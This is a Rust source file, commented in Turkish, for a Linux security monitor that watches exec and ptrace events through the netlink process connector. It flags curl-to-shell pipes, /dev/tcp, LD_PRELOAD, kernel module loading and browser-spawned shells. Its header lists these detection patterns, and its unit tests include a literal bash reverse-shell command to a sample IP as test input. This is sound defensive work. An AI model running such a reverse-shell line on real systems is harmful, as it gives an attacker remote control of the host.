//! Süreç algılayıcısı: çekirdek süreç bağlayıcısı (netlink proc connector,
//! CAP_NET_ADMIN). Her `exec` ve `ptrace` bağlanması anında gelir; eBPF
//! gerektirmez. Olay yalnız bir işaret tetiklenirse üretilir (gürültüsüz).
//!
//! exec'te bakılanlar: geçici dizin/silinmiş ikili, komut satırı kalıpları
//! (curl|sh, base64|sh, /dev/tcp, nc -e…), boru ile curl→sh zinciri,
//! LD_PRELOAD, insmod/modprobe, tarayıcının kabuk/indirici başlatması,
//! geçici dizindeki/İndirilenler'deki betiğin yorumlayıcıyla çalıştırılması.

use crate::ag::surec_isaretleri;
use crate::izin::Izinler;
use crate::olay::{Olay, Tur};
use crate::proc::{self, Surec};
use crate::tara;
use serde_json::json;
use std::sync::mpsc::Sender;
use std::sync::{Arc, RwLock};

const NETLINK_CONNECTOR: i32 = 11;
const CN_IDX_PROC: u32 = 1;
const CN_VAL_PROC: u32 = 1;
const PROC_CN_MCAST_LISTEN: u32 = 1;
const PROC_EVENT_EXEC: u32 = 0x0000_0002;
const PROC_EVENT_PTRACE: u32 = 0x0000_0100;
const NLMSG_DONE: u16 = 3;

#[derive(Debug, PartialEq, Eq)]
pub enum CekirdekOlayi {
    Exec { pid: i32, tgid: i32 },
    Ptrace { pid: i32, tgid: i32, izleyen_pid: i32, izleyen_tgid: i32 },
}

/// nlmsghdr(16) + cn_msg(20) + proc_event{what,cpu,ts(8), union}.
pub fn ileti_ayristir(b: &[u8]) -> Option<CekirdekOlayi> {
    let u32_al = |o: usize| b.get(o..o + 4).map(|x| u32::from_ne_bytes(x.try_into().unwrap()));
    let idx = u32_al(16)?;
    if idx != CN_IDX_PROC {
        return None;
    }
    let ne = u32_al(36)?;
    let v = 36 + 16;
    let i = |o: usize| u32_al(v + o).map(|x| x as i32);
    match ne {
        PROC_EVENT_EXEC => Some(CekirdekOlayi::Exec { pid: i(0)?, tgid: i(4)? }),
        PROC_EVENT_PTRACE => Some(CekirdekOlayi::Ptrace { pid: i(0)?, tgid: i(4)?, izleyen_pid: i(8)?, izleyen_tgid: i(12)? }),
        _ => None,
    }
}

fn baglayici_soketi() -> std::io::Result<i32> {
    unsafe {
        let fd = libc::socket(libc::AF_NETLINK, libc::SOCK_DGRAM | libc::SOCK_CLOEXEC, NETLINK_CONNECTOR);
        if fd < 0 {
            return Err(std::io::Error::last_os_error());
        }
        let mut adr: libc::sockaddr_nl = std::mem::zeroed();
        adr.nl_family = libc::AF_NETLINK as u16;
        adr.nl_groups = CN_IDX_PROC;
        adr.nl_pid = 0;
        if libc::bind(fd, (&adr as *const libc::sockaddr_nl).cast(), std::mem::size_of::<libc::sockaddr_nl>() as u32) < 0 {
            let e = std::io::Error::last_os_error();
            libc::close(fd);
            return Err(e);
        }
        let boy: libc::c_int = 8 * 1024 * 1024;
        libc::setsockopt(fd, libc::SOL_SOCKET, libc::SO_RCVBUFFORCE, (&boy as *const i32).cast(), 4);
        // Abonelik iletisi.
        let mut m = Vec::with_capacity(40);
        m.extend_from_slice(&40u32.to_ne_bytes()); // nlmsg_len
        m.extend_from_slice(&NLMSG_DONE.to_ne_bytes()); // nlmsg_type
        m.extend_from_slice(&0u16.to_ne_bytes()); // flags
        m.extend_from_slice(&0u32.to_ne_bytes()); // seq
        m.extend_from_slice(&(libc::getpid() as u32).to_ne_bytes()); // pid
        m.extend_from_slice(&CN_IDX_PROC.to_ne_bytes());
        m.extend_from_slice(&CN_VAL_PROC.to_ne_bytes());
        m.extend_from_slice(&0u32.to_ne_bytes()); // seq
        m.extend_from_slice(&0u32.to_ne_bytes()); // ack
        m.extend_from_slice(&4u16.to_ne_bytes()); // len
        m.extend_from_slice(&0u16.to_ne_bytes()); // flags
        m.extend_from_slice(&PROC_CN_MCAST_LISTEN.to_ne_bytes());
        if libc::send(fd, m.as_ptr().cast(), m.len(), 0) < 0 {
            let e = std::io::Error::last_os_error();
            libc::close(fd);
            return Err(e);
        }
        Ok(fd)
    }
}

pub struct SurecIzleyici {
    gonder: Sender<Olay>,
    izinler: Arc<RwLock<Izinler>>,
    kendi_pid: i32,
}

const HATA_AYIKLAYICILAR: &[&str] = &["gdb", "strace", "ltrace", "lldb", "perf", "valgrind", "rr", "gdbserver"];

impl SurecIzleyici {
    pub fn yeni(gonder: Sender<Olay>, izinler: Arc<RwLock<Izinler>>) -> Self {
        SurecIzleyici { gonder, izinler, kendi_pid: std::process::id() as i32 }
    }

    pub fn calis(self) {
        let fd = match baglayici_soketi() {
            Ok(fd) => fd,
            Err(e) => {
                let _ = self.gonder.send(Olay::yeni(
                    Tur::KalkanDurumu,
                    "surec",
                    format!("Süreç izleme başlatılamadı: {e}"),
                    json!({"hata": e.to_string()}),
                ));
                return;
            }
        };
        let mut tampon = vec![0u8; 8192];
        loop {
            let n = unsafe { libc::recv(fd, tampon.as_mut_ptr().cast(), tampon.len(), 0) };
            if n <= 0 {
                let e = std::io::Error::last_os_error();
                if e.raw_os_error() == Some(libc::ENOBUFS) {
                    let _ = self.gonder.send(Olay::yeni(
                        Tur::KalkanDurumu,
                        "surec-tasma",
                        "Süreç olayları taştı; bazı çalıştırmalar incelenemedi",
                        json!({}),
                    ));
                }
                continue;
            }
            match ileti_ayristir(&tampon[..n as usize]) {
                Some(CekirdekOlayi::Exec { pid, tgid }) if pid == tgid => self.exec(pid),
                Some(CekirdekOlayi::Ptrace { tgid, izleyen_tgid, .. }) if izleyen_tgid > 0 => self.ptrace(tgid, izleyen_tgid),
                _ => {}
            }
        }
    }

    fn exec(&self, pid: i32) {
        let Some(s) = Surec::oku(pid) else { return };
        // `curl … | sh`: kabuk exec olduğu anda indirici henüz exec olmamış
        // olabilir (yarış). İndirici tarafında da bak: stdout'u boruysa kısa
        // süre sonra borunun okuyanını değerlendir.
        if proc::INDIRICILER.contains(&proc::yalin_ad(&s.ad))
            && proc::fd_hedefi(pid, 1).is_some_and(|h| h.starts_with("pipe:"))
        {
            let gonder = self.gonder.clone();
            let izinler = self.izinler.clone();
            let ppid = s.ppid;
            let _ = std::thread::Builder::new().name("boru".into()).spawn(move || {
                std::thread::sleep(std::time::Duration::from_millis(200));
                let Some(boru) = proc::fd_hedefi(pid, 1) else { return };
                for kardes in proc::cocuklar(ppid) {
                    if kardes == pid || proc::fd_hedefi(kardes, 0).as_deref() != Some(boru.as_str()) {
                        continue;
                    }
                    let Some(k) = Surec::oku(kardes) else { continue };
                    // exec etmemiş alt kabuk (ör. `curl | kabuk_fonksiyonu`) ebeveyninin
                    // komut satırını taşır; gerçek `| sh` exec ettiği için farklıdır.
                    let alt_kabuk = Surec::oku(ppid).is_some_and(|e| e.komut == k.komut);
                    if !alt_kabuk && (proc::kabuk_mu(&k.ad) || proc::yorumlayici_mi(&k.ad)) {
                        let izin = izinler.read().map(|i| i.clone()).unwrap_or_default();
                        if let Some(o) = exec_degerlendir(&k, &izin) {
                            let _ = gonder.send(o);
                        }
                    }
                }
            });
        }
        if let Some(o) = exec_degerlendir(&s, &self.izinler.read().map(|i| i.clone()).unwrap_or_default()) {
            let _ = self.gonder.send(o);
        }
    }

    fn ptrace(&self, hedef: i32, izleyen: i32) {
        let h = Surec::oku(hedef);
        let i = Surec::oku(izleyen);
        let iad = i.as_ref().map(|s| proc::yalin_ad(&s.ad).to_string()).unwrap_or_default();
        let mut o = Olay::yeni(
            Tur::PtraceEnjeksiyon,
            format!("{} -> {}", i.as_ref().map(|s| s.yol.as_str()).unwrap_or("?"), h.as_ref().map(|s| s.yol.as_str()).unwrap_or("?")),
            format!("{iad} → PID {hedef} (ptrace)"),
            json!({"izleyen": i.as_ref().map(Surec::json), "hedef": h.as_ref().map(Surec::json),
                   "surec": i.as_ref().map(Surec::json)}),
        );
        if HATA_AYIKLAYICILAR.contains(&iad.as_str()) {
            o = o.isaret("hata_ayiklayici");
        }
        if h.as_ref().is_some_and(|h| h.ppid == izleyen) {
            o = o.isaret("cocuguna");
        }
        if hedef == self.kendi_pid {
            o = o.isaret("kalkan_hedef");
        }
        if let (Some(h), Some(i)) = (&h, &i) {
            if h.uid != i.uid {
                o = o.isaret("kullanici_disi");
            }
            if proc::tarayici_mi(&h.ad) && !proc::tarayici_mi(&i.ad) {
                o = o.isaret("tarayici_profil_erisimi");
            }
        }
        o = surec_isaretleri(o, i.as_ref());
        let _ = self.gonder.send(o);
    }
}

/// exec anındaki saf değerlendirme (test edilebilir). `None` = sessiz.
pub fn exec_degerlendir(s: &Surec, izin: &Izinler) -> Option<Olay> {
    let mut isaretler: Vec<&'static str> = Vec::new();
    let mut tur = Tur::SupheliCalistirma;
    let mut veri = json!({"surec": s.json()});

    if proc::gecici_mi(&s.yol) {
        isaretler.push("gecici_dizin");
    }
    if s.silinmis_mi() {
        isaretler.push("silinmis_ikili");
    }
    // Modül yükleme aşağıda argümanlara bakılarak ayrıca değerlendirilir (-r hariç).
    isaretler.extend(tara::komut_isaretleri(&s.komut).into_iter().filter(|i| *i != "modul_yukleme"));

    // Yorumlayıcıyla çalıştırılan betik dosyası: `bash /tmp/x.sh`, `python3 ~/İndirilenler/a.py`.
    if proc::kabuk_mu(&s.ad) || proc::yorumlayici_mi(&s.ad) {
        if let Some(betik) = s.argv.iter().skip(1).find(|a| !a.starts_with('-') && a.starts_with('/')) {
            if proc::gecici_mi(betik) || proc::indirme_dizininde_mi(betik) {
                isaretler.push(if proc::gecici_mi(betik) { "gecici_dizin" } else { "indirme_dizini" });
                isaretler.push("kabuk");
                if let Ok(mut f) = std::fs::File::open(betik) {
                    if let Ok(r) = tara::rapor(betik, &mut f) {
                        isaretler.extend(r.isaretler.iter().filter(|i| **i != "calistirilabilir"));
                    }
                }
                veri["betik"] = json!(betik);
            }
        }
        // curl ... | sh : kabuğun stdin'i bir boru ve borunun yazanı indirici.
        if let Some(indirici) = boru_kaynagi(s) {
            isaretler.push("curl_pipe_sh");
            veri["boru_kaynagi"] = indirici.json();
        }
    }

    // LD_PRELOAD
    if let Some(on) = proc::ortam(s.pid, "LD_PRELOAD").filter(|v| !v.trim().is_empty()) {
        let hepsi_izinli = on.split([':', ' ']).filter(|x| !x.is_empty()).all(|x| izin.onyukleme.contains(x));
        if !hepsi_izinli {
            tur = Tur::LdPreload;
            isaretler.push("ld_preload_env");
            if on.split([':', ' ']).any(proc::gecici_mi) {
                isaretler.push("gecici_dizin");
            }
            veri["ld_preload"] = json!(on);
        }
    }

    // Modül yükleme (çekirdeğin kendi modprobe çağrıları — ebeveyn kthreadd — hariç).
    let ad = proc::yalin_ad(&s.ad);
    if matches!(ad, "insmod" | "modprobe" | "kmod") && s.ppid != 2 {
        let modul = s.argv.iter().skip(1).find(|a| !a.starts_with('-')).cloned().unwrap_or_default();
        if !s.argv.iter().any(|a| a == "-r" || a == "--remove") && !modul.is_empty() {
            tur = Tur::CekirdekModulu;
            isaretler.push("modul_yukleme");
            veri["modul"] = json!(modul);
        }
    }

    // Tarayıcının başlattığı kabuk/indirici/geçici ikili.
    let atalar = proc::atalar(s.pid, 6);
    if !proc::tarayici_mi(&s.ad) && atalar.iter().any(|a| proc::tarayici_mi(&a.ad)) {
        let tehlikeli = proc::kabuk_mu(&s.ad)
            || proc::yorumlayici_mi(&s.ad)
            || proc::INDIRICILER.contains(&ad)
            || proc::gecici_mi(&s.yol)
            || proc::indirme_dizininde_mi(&s.yol);
        if tehlikeli {
            if tur == Tur::SupheliCalistirma {
                tur = Tur::TarayiciRiski;
            }
            isaretler.push("tarayici_alt_sureci");
        }
    }

    if isaretler.is_empty() {
        return None;
    }
    // Tek başına "kabuk" ya da "indirme_dizini" (bash ~/İndirilenler/x.sh hiç
    // kalıp içermiyorsa) yine bildirilir ama düşük puanla; yalnız "root" yok.
    if s.uid == 0 {
        isaretler.push("root");
    }
    if izin.surec_izinli(&s.yol) {
        isaretler.push("izinli");
    }
    veri["agac"] = proc::agac_json(&atalar);
    let baslik = format!("{} çalıştırıldı", s.ikili_adi());
    let mut o = Olay::yeni(tur, "", baslik, veri).isaretler(isaretler);
    o.ozne = format!("{} {}", s.yol, o.isaretler.join(","));
    // Modül olayı /proc/modules denetimiyle aynı özneyi taşısın (tek uyarı).
    if let Some(m) = o.veri.get("modul").and_then(|m| m.as_str()) {
        o.ozne = format!("modul {}", modul_adi(m));
    }
    Some(o)
}

/// `/tmp/rk.ko` → `rk`, `snd-dummy` → `snd_dummy` (/proc/modules biçimi).
pub fn modul_adi(arg: &str) -> String {
    let ad = arg.rsplit('/').next().unwrap_or(arg);
    let ad = ad.split(".ko").next().unwrap_or(ad);
    ad.replace('-', "_")
}

/// Kabuğun stdin'i `pipe:[X]` ise, aynı borunun yazma ucunu (fd 1) tutan
/// kardeş indiriciyi bulur.
fn boru_kaynagi(s: &Surec) -> Option<Surec> {
    let stdin = proc::fd_hedefi(s.pid, 0)?;
    if !stdin.starts_with("pipe:") {
        return None;
    }
    for kardes in proc::cocuklar(s.ppid) {
        if kardes == s.pid {
            continue;
        }
        if proc::fd_hedefi(kardes, 1).as_deref() == Some(stdin.as_str()) {
            let k = Surec::oku(kardes)?;
            if proc::INDIRICILER.contains(&proc::yalin_ad(&k.ad)) {
                return Some(k);
            }
        }
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;

    fn ileti(ne: u32, alanlar: &[u32]) -> Vec<u8> {
        let mut b = vec![0u8; 36];
        b[16..20].copy_from_slice(&CN_IDX_PROC.to_ne_bytes());
        b.extend_from_slice(&ne.to_ne_bytes());
        b.extend_from_slice(&0u32.to_ne_bytes());
        b.extend_from_slice(&0u64.to_ne_bytes());
        for a in alanlar {
            b.extend_from_slice(&a.to_ne_bytes());
        }
        b
    }

    #[test]
    fn ileti_ayristirma() {
        assert_eq!(ileti_ayristir(&ileti(PROC_EVENT_EXEC, &[10, 10])), Some(CekirdekOlayi::Exec { pid: 10, tgid: 10 }));
        assert_eq!(
            ileti_ayristir(&ileti(PROC_EVENT_PTRACE, &[5, 5, 9, 9])),
            Some(CekirdekOlayi::Ptrace { pid: 5, tgid: 5, izleyen_pid: 9, izleyen_tgid: 9 })
        );
        assert_eq!(ileti_ayristir(&ileti(1, &[1, 1, 2, 2])), None);
    }

    fn surec(yol: &str, argv: &[&str]) -> Surec {
        Surec {
            pid: i32::MAX - 7, // olmayan pid: /proc okumaları boş döner
            ppid: 1,
            ad: yol.rsplit('/').next().unwrap().chars().take(15).collect(),
            komut: argv.join(" "),
            argv: argv.iter().map(|s| s.to_string()).collect(),
            yol: yol.into(),
            uid: 1000,
            tracer: 0,
        }
    }

    #[test]
    fn exec_kurallari() {
        let i = Izinler::default();
        assert!(exec_degerlendir(&surec("/usr/bin/ls", &["ls", "-la"]), &i).is_none());
        let o = exec_degerlendir(&surec("/dev/shm/.x", &["/dev/shm/.x"]), &i).unwrap();
        assert!(o.var_mi("gecici_dizin"));
        let o = exec_degerlendir(&surec("/usr/bin/bash", &["bash", "-c", "bash -i >& /dev/tcp/1.2.3.4/9 0>&1"]), &i).unwrap();
        assert!(o.var_mi("dev_tcp"));
        assert!(crate::kural::degerlendir(&o).skor >= 80);
        let o = exec_degerlendir(&surec("/usr/sbin/insmod", &["insmod", "/tmp/rk.ko"]), &i).unwrap();
        assert_eq!(o.tur, Tur::CekirdekModulu);
        assert_eq!(o.ozne, "modul rk");
        assert_eq!(modul_adi("snd-dummy"), "snd_dummy");
        assert!(exec_degerlendir(&surec("/usr/sbin/modprobe", &["modprobe", "-r", "x"]), &i).is_none());
        let izin = Izinler::ayristir("surec /dev/shm/.x");
        assert_eq!(crate::kural::degerlendir(&exec_degerlendir(&surec("/dev/shm/.x", &["x"]), &izin).unwrap()).skor, 0);
    }
}
